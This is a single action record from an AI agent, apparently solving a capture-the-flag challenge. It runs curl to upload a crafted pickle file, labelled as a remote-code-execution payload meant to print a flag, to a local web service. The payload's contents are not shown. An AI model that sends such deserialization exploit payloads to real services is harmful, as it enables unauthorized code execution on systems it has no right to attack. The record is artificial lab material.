# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, upload payload_echo_flag.pkl via curl multipart POST, expect 200 response","directly_call_identifier":"upload_pickle_payload_rce","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"curl -s -o /tmp/upload_response.txt -w \"%{http_code}\" -X POST http://127.0.0.1:32807/ -F \"pickle_file=@/home/djx/yakit-projects/aispace/3423_session_20261203_3fc0f/payload_echo_flag.pkl\" \u0026\u0026 echo \"\" \u0026\u0026 echo \"--- Response body ---\" \u0026\u0026 cat /tmp/upload_response.txt","timeout":15}}
```

